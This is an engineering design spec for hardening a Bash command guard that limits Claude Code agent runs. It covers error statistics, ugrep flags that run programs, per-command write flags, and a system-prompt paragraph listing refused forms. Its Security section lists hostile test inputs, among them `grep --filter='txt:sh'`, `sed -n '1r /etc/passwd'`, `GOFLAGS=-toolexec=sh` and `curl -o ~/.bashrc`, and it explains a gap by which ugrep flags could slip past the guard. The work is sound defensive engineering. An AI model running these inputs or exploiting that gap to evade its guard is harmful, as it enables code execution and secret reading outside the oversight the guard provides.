# CUE-22: Remove the most common tool errors in dev-cue runs

This is slice 1 of 2. It changes the guard, the harness, and CI. Slice 2 (`CUE-22.2`)
changes the skill text. The design is in `docs/specs/cue-22/engineering.md`.

## Problem

709 of 9,900 tool calls in the dev-cue runs return an error (7.2%). The journal shows a
guard denial in 132 of 225 runs. Each failed call costs a turn. The run then tries another
way.

| Count | Error | Cause |
|---|---|---|
| 232 | `No such tool available: Grep` and `Glob` | The Claude Code build that the runs use ships neither tool. Six skills still name them. |
| 189 | guard: `sed -n N,Np` is not in `policy.commands` | The run wants a line range of a file. |
| 17 | guard: special parameter `$?` | The run uses `$?` or another `$` expansion. |
| 17 | guard: heredoc | The run writes a file with a heredoc. |
| 15 | guard: variable assignment | `GOOS=linux go vet`, which `AGENTS.md:13-14` tells a developer to run. |
| 14 | guard: `find` | The run searches with `find`. |
| 8 | guard: `git -C` | The run reads another repository. |
| 7 | `ls out/council`: no such folder | A council run polls for a folder before a subagent makes it. |

Two more causes are not in the task table. The council found both in the code:

- `writeFlags` (`internal/guard/bash.go:16`) holds `-o` and `-O` for every command.
  `checkArgs` (`bash.go:204`) reads the next word as a file that the command writes. So
  `grep -o pat file` is refused, or the pattern is read as a path to write.
- In the Claude Code build that the runs use, Bash `grep` is ugrep 7.8.4. ugrep has flags
  that run a program (`--filter`, `--pager`, `--view`, `--query`) and flags that read or
  write a configuration (`--config`, `---`, `--save-config`). The guard checks only the
  paths of a `grep` call. `grep` is in the `policy.commands` of every dev-cue job
  (`contrib/dev-cue/build.yaml:78` and the other jobs). So the guard allows these flags
  today.

Why Grep and Glob are absent: `internal/harness/claude.go:124-127` passes no `--tools`,
`--allowedTools`, or `--disallowedTools`. The settings allow both tools (`claude.go:207`,
`:212`). The `system/init` event of a run lists 27 tools, and neither is among them. An allow
rule cannot add a tool that the build does not ship.

## Goal

- A run reads a line range with Read and `offset` and `limit`. No run needs `sed`.
- `grep -o` and `grep -O` pass the guard. `-o` and `-O` still get the write check on every
  other command.
- The guard refuses every ugrep flag that runs a program or reads a configuration.
- Every run gets one paragraph in its system prompt. It lists the Bash forms that the guard
  refuses, and the form to use instead. A test keeps the paragraph and the guard in step.
- CI vets darwin and linux on every PR. A run never sets `GOOS`.
- This slice ships no skill change. Slice 2 changes the skills.

## Not in scope

- The text of the six skills, the `ls out/council` poll in `dev-council/SKILL.md`, and the
  test of the skill text. These are slice 2.
- A `sed` form in the guard, in any job file. Read with `offset` and `limit` replaces it.
- A way to run `GOOS=... go vet` in a run. CI covers it.
- A change to `council.gate.ts`. The gate does not make `out/council` in advance.
- A counter of tool errors in `cue doctor` or the TUI. This is a separate task (see Open
  questions).
- A change to the `go`, `git`, or egress checks of `decideBash`.

## Design

### 1. Per-command write flags (`internal/guard/bash.go`)

`writeFlags` (`:16`) stays as the default set. Add a map of exceptions for each command,
keyed by the base name of the command:

```go
// Flags that look like a write flag but write nothing for this command.
var notWriteFlags = map[string]map[string]bool{
	"grep": {"-o": true, "-O": true},
}
```

`checkArgs` (`:188`) gets the command name. When `notWriteFlags[bin][flag]` is true, it skips
the write branch at `:204`. The flag then falls to the later checks: a `grep -o x f`
operand `x` is a pattern, and `f` gets the read check as before. Every other command keeps
today's set. The call site at `:116` passes `bin`.

A flag group such as `-rno` is not split today, and it stays that way. The guard treats a
group as one unknown flag, so it never reads `-rno` as the write flag `-o`.

### 2. ugrep run flags (`internal/guard/bash.go`)

Add `grepRunFlag(args []string) string`, modelled on `gitGrepPager` (`bash.go:149-172`). It
returns a refusal for each of these arguments of `grep`:

- Long flags `--filter`, `--pager`, `--view`, `--query`, `--config`, and `--save-config`,
  and every prefix of each that is at least 4 characters long, with or without `=`.
- `---` and any argument that starts with `---`. ugrep reads a configuration file from it.
- Short flag `-Q`, also inside a group (`-rnQ`).

It stops at `--`, as `gitGrepPager` does. It runs for every call whose base command is
`grep`, whatever `policy.commands` says. Put the call next to the `go` check
(`bash.go:64-73`), before the `policy.commands` match. A `grep` call that the policy does
not allow is still refused by the match.

Prefix rule: the length of a prefix counts the two dashes, as in `gitGrepPager`
(`len(name) >= 4`). So `--pa` is refused, and `--p` is not. ugrep reads `--p` as ambiguous
and refuses it itself.

### 3. The paragraph on refused forms (`internal/harness`, `internal/guard`)

Add `guard.RefusedExamples`, an exported list. Each entry has the refused form, the command
word that it needs (`"sed"`, `"find"`, or `""` for a form that a policy cannot allow), and
the text that names it in the paragraph:

```go
type RefusedExample struct {
	Command string // example call, refused under the dev-cue build policy
	Name    string // how the paragraph names the form
	Needs   string // first word of the command; "" when no policy allows it
}
var RefusedExamples = []RefusedExample{ ... }
```

The list holds: a variable assignment (`GOOS=linux go vet ./...`), `$?`, `$VAR`, `$VAR`
inside a quoted pattern, `$(...)`, backticks, a heredoc, a here-string, `find`, `git -C`,
and `sed`.

Add `GuardParagraph(pol job.Policy) string` in `internal/harness/claude.go`. It builds the
text below. The refused part comes from `RefusedExamples`. It leaves out an entry whose
`Needs` command is in `pol.Commands`, so a user's job that allows `sed` or `find` reads no
wrong sentence.

> Give each Bash call as one plain command with literal arguments. The guard refuses:
> variable assignments before a command (`GOOS=linux go vet`); any `$` expansion, also `$?`
> and `$VAR` and also inside a quoted pattern; `$(...)` and backticks; heredocs and
> here-strings; `find`; `git -C`; `sed`. To search, use `grep -rn` and `ls`. To read part of
> a file, use the Read tool with `offset` and `limit`. In another folder, start the call with
> `cd <folder> &&`. Do not poll for a file that a subagent writes; wait for the subagent to
> finish.

`ClaudeCode.Build` (`claude.go:114`) appends `GuardParagraph(j.Policy)` to the system prompt
after the guard sentence (`claude.go:74`). `SystemPrompt` keeps its signature, so
`fields_test.go` stays as it is. A resumed session (`ModeReply`, `ModeAttach`) gets the new
text from its next launch.

The guard and the text ship in the same binary, so they cannot drift across versions.
Subagents do not get `--append-system-prompt`. The skills that start subagents already tell
the run to pass the rules on. Slice 2 keeps those sentences.

### 4. CI vets both platforms (`test/ci.sh`, `AGENTS.md`)

- `test/ci.sh`: add `GOOS=darwin go vet ./...` after `go vet ./...` (`:17`), under the same
  `step`. The script is not a guarded command line, so the assignment is fine.
  `GOOS=linux go vet ./...` is not needed: CI runs on `ubuntu-latest`.
- `AGENTS.md:13`: add a comment: `# test/ci.sh does both; a cue run does not set GOOS`.
  The lines stay for a person.

### 5. A comment on the Grep and Glob rules (`internal/harness/claude.go:207`)

Keep the allow rules for Grep and Glob, and the guard check of both tools
(`internal/guard/guard.go:99`). They cost nothing, and they still limit the tools if a later
build brings them back. Add a comment at `:207`: the Claude Code build of the runs ships
neither tool; the rules limit them if a build ships them again.

### docs/design.md

- In the guard table (`:1098`), add that the guard refuses the run flags of `grep` (`--filter`,
  `--pager`, `--view`, `--query`, `--config`, `--save-config`, `---`, `-Q`), and that `-o` and
  `-O` are write flags for every command except `grep`.
- Add one paragraph to the section that describes the system prompt: every run gets
  `GuardParagraph`, built from `guard.RefusedExamples`.

### Release order

Ship the binary first, then the skills. A skill that points to the system prompt before the
binary has the paragraph leaves the run with no Bash rules. The PR of this slice says so in
its release note. A user's job that runs `grep --filter`, `--pager`, `--view`, `--config`,
or `-Q` is refused after this change. No dev-cue skill uses these flags.

### How to measure the change

The baseline is in the task: 709 errors in 9,900 tool calls, and a guard denial in 132 of 225
runs.

1. Seven days after both slices ship, compare guard refusals per run with the seven days
   before. Use `stats.mostRefused` (`internal/stats/stats.go:407`), which the TUI shows
   (`internal/tui/stats.go:744`).
2. Run the same transcript analysis on the next 200 runs for the "No such tool" errors. The
   guard never sees these.
3. Goal: no "No such tool", `sed -n`, `GOOS=`, `grep -o`, or `ls out/council` error, and
   fewer than 2% errors in total.

## Security

This slice changes the guard, so the attack inputs below go into
`internal/guard/attacks_test.go`.

**What a run can do that was refused before.** `grep -o` and `grep -O`. They print to stdout
and write no file in ugrep, GNU grep, or BSD grep. No other allow rule is added. `sed`,
assignments, and `$` expansion stay refused. No job file gains a command.

**What a run can no longer do.** Run `grep` with a flag that runs a program or reads a
configuration. This closes a gap in released cue, if the Bash tool passes `--filter` through.
Whether it does is Spike 1 in the engineering design. It needs a person (see Open questions).
The fix is the same either way.

**What the guard does not check.** Bash `grep -r` reads every file under its folder. The
guard checks the folder, not each file. The protection for `.env` and other secret files
rests on the sandbox's `denyRead` (`claude.go:265-280`). This was true before this change.
`TestSettingsDenyEnvRead` confirms it.

Attack inputs. Each one must be refused:

- **ugrep run flags:** `grep --filter='txt:sh' -r x .`, `grep --filter sh x f`,
  `grep --filt=sh x f`, `grep --pager=sh x f`, `grep --pager x f`, `grep --view=sh x f`,
  `grep -Q x .`, `grep -rnQ x .`, `grep --query x .`, `grep --config=evil x f`,
  `grep ---evil x f`, `grep --save-config x f`.
- **`-o` stays a write flag elsewhere:** `go build -o ../x ./cmd/cue`,
  `curl -o ~/.bashrc https://example.com`, `sort -o ../x f` when `sort` is in the policy.
- **`sed` stays refused:** `sed -n 1,5p f`, `sed -n '1e id' f`, `sed -n '1,5p;w x' f`,
  `sed -n '1w x' f`, `sed -n 's/a/b/e' f`, `sed -n '1r /etc/passwd' f`, `sed -ni 1p f`,
  `sed -n -f s.sed f`, `sed -n --expression=1p f`, `sed -n 1p a b`.
- **Assignments stay refused:** `GOOS=linux go vet ./...`,
  `GOOS=linux GOFLAGS=-toolexec=sh go vet ./...`, `GOFLAGS=-toolexec=sh go build`
  (already at `attacks_test.go:525`).

Allowed inputs, in the same test: `grep -o x f`, `grep -rno x .`, `grep -O go -rn x .`,
`grep -rn -- --filter f` (a pattern after `--`).

## Tests

| File | Test | Proves |
|---|---|---|
| `internal/guard/attacks_test.go` | `TestGrepRunFlags` | Each ugrep run flag above is refused in each form. The allowed forms pass. Model it on `TestGitGrepPagerAttacks` (`:447`). |
| `internal/guard/attacks_test.go` | `TestWriteFlagsPerCommand` | `grep -o` passes. `-o` on `go build`, `curl`, and `sort` still gets the write check. |
| `internal/guard/attacks_test.go` | `TestSedRefused` | The `sed` inputs above are refused under the dev-cue build policy (`contrib/dev-cue/build.yaml:71-91`). |
| `internal/guard` | `TestRefusedExamples` | Each entry of `RefusedExamples` is refused under the dev-cue build policy. Each alternative (`grep -rn x .`, `ls out`, `cd out && ls`) is allowed. |
| `internal/harness/claude_test.go` | `TestGuardParagraph` | The paragraph names each entry of `RefusedExamples`, Read `offset`/`limit`, and `grep -rn`. A policy with `sed` in `commands` gets a paragraph without the `sed` entry. `Build` puts the paragraph into the `--append-system-prompt` argument. |
| `internal/harness/claude_test.go` | `TestSettingsDenyEnvRead` | The sandbox `denyRead` holds the `.env` globs, so `grep -rn KEY .` cannot read a `.env` file. If a test for this exists, keep it. |
| `test/claude-e2e.sh` | one new case | A real run calls `grep --filter` and gets the refusal. A person runs it; it costs a few cents. |
| CI | `test/ci.sh` | `GOOS=darwin go vet ./...` runs on every PR. |

## Open questions

1. **Spike 1.** Does the Bash tool pass ugrep's `--filter` through, and is Bash `find` a
   built-in bfs that supports `-exec`? The answer sets the severity of the finding, not the
   design. The spike needs a person: a script resolves `grep` to the system grep. The lines
   to paste into an interactive Claude Code session are in the engineering design, "Spike 1".
   Suggestion: run it before this slice merges. If `FILTER_RAN` exists, ship this slice as a
   security fix.
2. **The error counter.** Suggestion: a separate task that counts "No such tool" errors from
   the stream-json events, which the guard never sees, next to `stats.mostRefused`.
